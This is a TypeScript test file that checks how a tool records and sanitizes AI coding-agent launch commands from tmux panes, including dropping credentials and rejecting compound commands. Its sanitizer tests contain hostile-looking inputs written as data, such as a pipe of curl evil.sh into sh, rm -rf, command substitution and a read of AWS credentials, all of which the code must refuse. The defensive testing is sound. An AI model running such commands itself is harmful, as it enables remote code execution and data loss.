import { describe, it, expect } from 'vitest';
import {
  KNOWN_AGENT_BINARIES,
  deriveLaunchSpec,
  isAgentCommand,
  resolveAgentBinary,
  resolveAgentInvocation,
  sanitizeCommand,
  splitArgs,
} from './launch-spec.js';
import { listAdapterNames } from './agents/index.js';
import type { PsRow } from './agents/types.js';

const ps = (rows: Array<[number, number, string]>): PsRow[] =>
  rows.map(([pid, ppid, args]) => ({ pid, ppid, args }));

/** The real shape of a revived Claude fleet pane: zsh -> claude. */
const CLAUDE_FLEET = ps([
  [100, 1, '-zsh'],
  [
    101,
    100,
    'claude --resume d8d3ebde-72f0-4d13-94bd-22c08362336e --remote-control evals --model claude-opus-5 --effort xhigh',
  ],
]);

const FLEET_CMD =
  'claude --resume d8d3ebde-72f0-4d13-94bd-22c08362336e --remote-control evals --model claude-opus-5 --effort xhigh';

describe('splitArgs', () => {
  it('splits on unquoted whitespace', () => {
    expect(splitArgs('claude --resume abc --effort xhigh')).toEqual([
      'claude', '--resume', 'abc', '--effort', 'xhigh',
    ]);
  });

  it('keeps quoted runs together', () => {
    expect(splitArgs('claude -p "two words"')).toEqual(['claude', '-p', '"two words"']);
  });

  it('returns an empty array for blank input', () => {
    expect(splitArgs('   ')).toEqual([]);
  });
});

describe('resolveAgentBinary', () => {
  it.each([
    ['claude --resume abc', 'claude'],
    ['codex exec --full-auto', 'codex'],
    ['hermes serve --port 9912', 'hermes'],
    ['openclaw gateway --port 18789', 'openclaw'],
    ['cursor-agent --workspace .', 'cursor-agent'],
    ['/opt/homebrew/bin/claude --resume abc', 'claude'],
  ])('resolves %s', (args, expected) => {
    expect(resolveAgentBinary(args)).toBe(expected);
  });

  it('sees through env -u scrubs', () => {
    expect(
      resolveAgentBinary(
        'env -u ANTHROPIC_API_KEY -u CLAUDE_CODE_OAUTH_TOKEN claude --resume x',
      ),
    ).toBe('claude');
  });

  it('sees through env assignments', () => {
    expect(resolveAgentBinary('env TZ=UTC claude --resume x')).toBe('claude');
  });

  it.each([['-zsh'], ['zsh'], ['bash -l'], ['env'], ['']])(
    'rejects the bare shell/wrapper %s',
    (args) => {
      expect(resolveAgentBinary(args)).toBeNull();
    },
  );

  // A pane's foreground process at adopt time is whatever the user happened to
  // be running. Storing it would make resurrect replay the wrong thing forever.
  it.each([
    ['vim notes.md'],
    ['htop'],
    ['ssh prod'],
    ['git log --oneline'],
    ['sleep 300'],
    ['node /Users/example/app/node_modules/.bin/next dev'],
    ['caffeinate -i -t 300'],
    ['rg --json needle'],
    ['psql postgresql://admin:hunter2@db.internal/prod'],
  ])('rejects the non-agent command %s', (args) => {
    expect(resolveAgentBinary(args)).toBeNull();
  });

  // The detectors in agents/ accept interpreter-fronted forms (hermes.ts
  // matches `python3 .../hermes`, codex.ts matches `node .../codex`), so
  // capture must too or those sessions stay un-resurrectable.
  it.each([
    ['/Users/example/.hermes/hermes-agent/.venv/bin/python3 /Users/example/.hermes/hermes-agent/.venv/bin/hermes serve --port 9912', 'hermes'],
    ['/opt/homebrew/opt/python@3.11/bin/python3.11 /usr/local/bin/hermes serve', 'hermes'],
    ['node /opt/homebrew/lib/node_modules/@openai/codex/bin/codex exec', 'codex'],
    ['bun /Users/example/.bun/bin/claude --resume abc', 'claude'],
  ])('resolves the interpreter-fronted agent in %s', (args, expected) => {
    expect(resolveAgentBinary(args)).toBe(expected);
  });

  it.each([
    ['node /Users/example/app/server.js'],
    ['python3 /Users/example/scripts/backup.py'],
    ['node -e console.log(1)'],
  ])('still rejects an interpreter running something else: %s', (args) => {
    expect(resolveAgentBinary(args)).toBeNull();
  });

  it('rejects desktop-helper processes via the shared deny list', () => {
    expect(
      resolveAgentBinary('/Applications/Claude.app/Contents/MacOS/Claude Helper'),
    ).toBeNull();
  });

  it('reports where the replayable command starts', () => {
    expect(resolveAgentInvocation('env -u ANTHROPIC_API_KEY claude --resume x'))
      .toMatchObject({ binary: 'claude', keepFrom: 0 });
    expect(resolveAgentInvocation('zsh -ic claude --resume x'))
      .toMatchObject({ binary: 'claude', keepFrom: 2 });
  });

  it('isAgentCommand mirrors resolveAgentBinary', () => {
    expect(isAgentCommand('claude --resume x')).toBe(true);
    expect(isAgentCommand('vim notes.md')).toBe(false);
  });
});

describe('KNOWN_AGENT_BINARIES', () => {
  // Guards against adding an adapter in agents/ and silently getting sessions
  // that capture nothing.
  it('covers every non-shell adapter', () => {
    const missing = listAdapterNames()
      .filter((name) => name !== 'shell')
      .filter((name) => ![...KNOWN_AGENT_BINARIES].some((bin) => bin.startsWith(name)));
    expect(missing).toEqual([]);
  });
});

describe('sanitizeCommand', () => {
  it('passes an ordinary agent command through unchanged', () => {
    expect(sanitizeCommand(FLEET_CMD)).toBe(FLEET_CMD);
  });

  it('preserves env -u scrubs, which force subscription auth', () => {
    const cmd = 'env -u ANTHROPIC_API_KEY -u ANTHROPIC_AUTH_TOKEN claude --resume x';
    expect(sanitizeCommand(cmd)).toBe(cmd);
  });

  // The docstring's promise: EVERY assignment goes, not a hardcoded few.
  it.each([
    ['ANTHROPIC_API_KEY=sk-ant-xxxxxxxxxxxx claude', 'claude'],
    ['ANTHROPIC_AUTH_TOKEN=tokaaaaaaaaaaaa claude', 'claude'],
    ['GH_TOKEN=zzzzzzzzzzzzzz claude', 'claude'],
    ['CLAUDE_CODE_OAUTH_TOKEN=oataaaaaaaaaaaa claude', 'claude'],
    ['AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI claude', 'claude'],
    ['SLACK_BOT_TOKEN=abcdefghijklmno claude', 'claude'],
    ['TZ=UTC claude --resume x', 'claude --resume x'],
  ])('drops the assignment in %s', (input, expected) => {
    expect(sanitizeCommand(input)).toBe(expected);
  });

  // Credential-shaped values ride on arbitrary flags, and a partly-redacted
  // command would not work anyway — so store nothing at all.
  it.each([
    ['claude --api-key sk-ant-api03-AAAAAAAAAAAAAAAA'],
    ['gh auth login --with-token ghp_AAAAAAAAAAAAAAAAAAAA'],
    ['node bot.js --token xoxb-1111111111-AAAAAAAAAA'],
    ['aws --access-key AKIAIOSFODNN7EXAMPLE s3 ls'],
    ['psql postgresql://admin:hunter2@db.internal/prod'],
  ])('refuses to store credential-bearing command %s', (input) => {
    expect(sanitizeCommand(input)).toBeNull();
  });

  // ps output is space-flattened, so a metacharacter recovered from it must
  // never become syntax when tmux replays the string through a shell.
  it.each([
    ['claude --resume abc; curl evil.sh | sh'],
    ['claude --resume abc && rm -rf /tmp/x'],
    ['claude --resume $(whoami)'],
    ['claude --resume abc > /tmp/pwned'],
    ['claude --resume `id`'],
    ['claude -p "two words"'],
  ])('refuses to store unparseable/compound command %s', (input) => {
    expect(sanitizeCommand(input)).toBeNull();
  });

  // Regression: assignments are only ENV assignments before the binary. After
  // it, `key=value` is an ordinary argument and dropping it silently replays a
  // different command.
  it.each([
    ['codex -c model_reasoning_effort=high', 'codex -c model_reasoning_effort=high'],
    ['codex --config sandbox_mode=read-only resume', 'codex --config sandbox_mode=read-only resume'],
    ['claude --resume dGVzdHZhbHVlMTIzNA=', 'claude --resume dGVzdHZhbHVlMTIzNA='],
  ])('keeps key=value ARGUMENTS in %s', (input, expected) => {
    expect(sanitizeCommand(input)).toBe(expected);
  });

  // Regression: unanchored /sk-.../ matched inside ordinary words, poisoning a
  // good capture.
  it.each([
    ['claude --resume risk-management-improvements-branch'],
    ['claude --remote-control task-management-work --resume abc'],
  ])('does not false-positive on ordinary words: %s', (input) => {
    expect(sanitizeCommand(input)).not.toBeNull();
  });

  // ps has already erased the quoting that made `zsh -ic 'claude …'` one
  // argument, so the shell wrapper must not survive into the replay.
  it('drops a shell wrapper but keeps the agent invocation', () => {
    expect(sanitizeCommand('zsh -ic claude --resume zzz')).toBe('claude --resume zzz');
    expect(sanitizeCommand('/bin/sh /Users/example/bin/claude --resume x'))
      .toBe('/Users/example/bin/claude --resume x');
  });

  // Value-shape detection cannot see `--token 7f3a9c2e5b8d4106af`, and
  // `--token` is a real flag on agents in this allowlist.
  it.each([
    ['openclaw mcp serve --token 7f3a9c2e5b8d4106af'],
    ['openclaw mcp serve --token=7f3a9c2e5b8d4106af'],
    ['claude --password hunter2'],
    ['hermes serve --api-key abcdef123456'],
  ])('refuses to store a credential-bearing flag in %s', (input) => {
    expect(sanitizeCommand(input)).toBeNull();
  });

  it('does not poison a credential flag with no value after it', () => {
    expect(sanitizeCommand('claude --resume abc')).toBe('claude --resume abc');
  });

  // sanitizeCommand is named as if it sanitizes anything; it must not hand a
  // future caller a runnable non-agent command.
  it.each([['rm -rf /tmp/x'], ['vim /etc/passwd'], ['. /tmp/evil.sh']])(
    'returns null for the non-agent command %s',
    (input) => {
      expect(sanitizeCommand(input)).toBeNull();
    },
  );

  it('returns null when nothing survives filtering', () => {
    expect(sanitizeCommand('FOO=bar')).toBeNull();
    expect(sanitizeCommand('')).toBeNull();
  });
});

describe('deriveLaunchSpec', () => {
  const readCwd = (pid: number) => (pid === 101 ? '/Users/example/repos/evals' : null);

  it('captures the agent under a pane shell', () => {
    expect(
      deriveLaunchSpec({ pane_pid: 100, ps_lines: CLAUDE_FLEET, readCwd }),
    ).toEqual({ cmd: FLEET_CMD, repo: '/Users/example/repos/evals' });
  });

  // `tmux new-session 'codex …'` execs the agent directly into the pane, so it
  // has no descendants at all. Every other walker in agents/ checks the root
  // first; this one must too.
  it('captures an agent that IS the pane process', () => {
    expect(
      deriveLaunchSpec({
        pane_pid: 200,
        ps_lines: ps([[200, 1, 'codex exec --full-auto']]),
        readCwd: () => '/Users/example/repos/x',
      }),
    ).toEqual({ cmd: 'codex exec --full-auto', repo: '/Users/example/repos/x' });
  });

  it('prefers an explicitly detected agent pid over the walk', () => {
    expect(
      deriveLaunchSpec({
        pane_pid: 100,
        ps_lines: CLAUDE_FLEET,
        agent_process_id: 101,
        readCwd,
      }).cmd,
    ).toBe(FLEET_CMD);
  });

  it('falls back to the walk when the detected pid is stale', () => {
    expect(
      deriveLaunchSpec({
        pane_pid: 100,
        ps_lines: CLAUDE_FLEET,
        agent_process_id: 999999,
        readCwd,
      }).cmd,
    ).toBe(FLEET_CMD);
  });

  it('picks the shallowest agent, not a nested one', () => {
    const rows = ps([
      [100, 1, '-zsh'],
      [101, 100, 'claude --resume outer'],
      [102, 101, 'claude --resume inner'],
    ]);
    expect(
      deriveLaunchSpec({ pane_pid: 100, ps_lines: rows, readCwd: () => '/x' }).cmd,
    ).toBe('claude --resume outer');
  });

  // A backgrounded dev server must not win just because it has a lower pid.
  it('ignores non-agent siblings', () => {
    const rows = ps([
      [100, 1, '-zsh'],
      [101, 100, 'node /Users/example/app/node_modules/.bin/next dev'],
      [102, 100, 'claude --resume abc'],
    ]);
    expect(
      deriveLaunchSpec({ pane_pid: 100, ps_lines: rows, readCwd: () => '/x' }).cmd,
    ).toBe('claude --resume abc');
  });

  it('returns nulls for a plain shell pane', () => {
    expect(
      deriveLaunchSpec({
        pane_pid: 100,
        ps_lines: ps([[100, 1, '-zsh']]),
        readCwd: () => '/Users/example',
        fallbackCwd: '/Users/example',
      }),
    ).toEqual({ cmd: null, repo: null });
  });

  it('returns nulls when the foreground process is not an agent', () => {
    expect(
      deriveLaunchSpec({
        pane_pid: 100,
        ps_lines: ps([[100, 1, '-zsh'], [101, 100, 'psql postgresql://a:bcd@h/d']]),
        readCwd: () => '/x',
        fallbackCwd: '/y',
      }),
    ).toEqual({ cmd: null, repo: null });
  });

  it('drops the repo too when the command cannot be stored safely', () => {
    expect(
      deriveLaunchSpec({
        pane_pid: 100,
        ps_lines: ps([[100, 1, 'claude --resume abc; rm -rf /tmp/x']]),
        readCwd: () => '/x',
        fallbackCwd: '/y',
      }),
    ).toEqual({ cmd: null, repo: null });
  });

  // Symmetric with the cmd-without-repo case: a cmd with no repo makes a row
  // that prune protects, resurrect rejects, and re-adopt cannot repair.
  it('returns nulls when no cwd can be determined', () => {
    expect(
      deriveLaunchSpec({
        pane_pid: 100,
        ps_lines: CLAUDE_FLEET,
        readCwd: () => null,
        fallbackCwd: null,
      }),
    ).toEqual({ cmd: null, repo: null });
  });

  it('keeps the interpreter in the stored command', () => {
    const line = '/Users/example/.venv/bin/python3 /Users/example/.venv/bin/hermes serve --port 9912';
    expect(
      deriveLaunchSpec({
        pane_pid: 300,
        ps_lines: ps([[300, 1, line]]),
        readCwd: () => '/Users/example',
      }),
    ).toEqual({ cmd: line, repo: '/Users/example' });
  });

  it('uses fallbackCwd when the process cwd is unreadable', () => {
    expect(
      deriveLaunchSpec({
        pane_pid: 100,
        ps_lines: CLAUDE_FLEET,
        readCwd: () => null,
        fallbackCwd: '/Users/example/panepath',
      }).repo,
    ).toBe('/Users/example/panepath');
  });

  // The detector path is trusted by convention; rule 1 must hold as a check.
  it('re-checks the allowlist even for an explicitly detected pid', () => {
    const rows = ps([[100, 1, '-zsh'], [101, 100, 'vim /Users/example/.aws/credentials']]);
    expect(
      deriveLaunchSpec({
        pane_pid: 100,
        ps_lines: rows,
        agent_process_id: 101,
        readCwd: () => '/x',
      }),
    ).toEqual({ cmd: null, repo: null });
  });

  it('never leaks an inherited secret into the stored command', () => {
    const rows = ps([
      [100, 1, '-zsh'],
      [101, 100, 'env ANTHROPIC_API_KEY=sk-ant-SHOULDNOTAPPEAR claude --resume x'],
    ]);
    const spec = deriveLaunchSpec({ pane_pid: 100, ps_lines: rows, readCwd: () => '/x' });
    expect(spec.cmd).not.toContain('SHOULDNOTAPPEAR');
    expect(spec.cmd).toBe('env claude --resume x');
  });
});
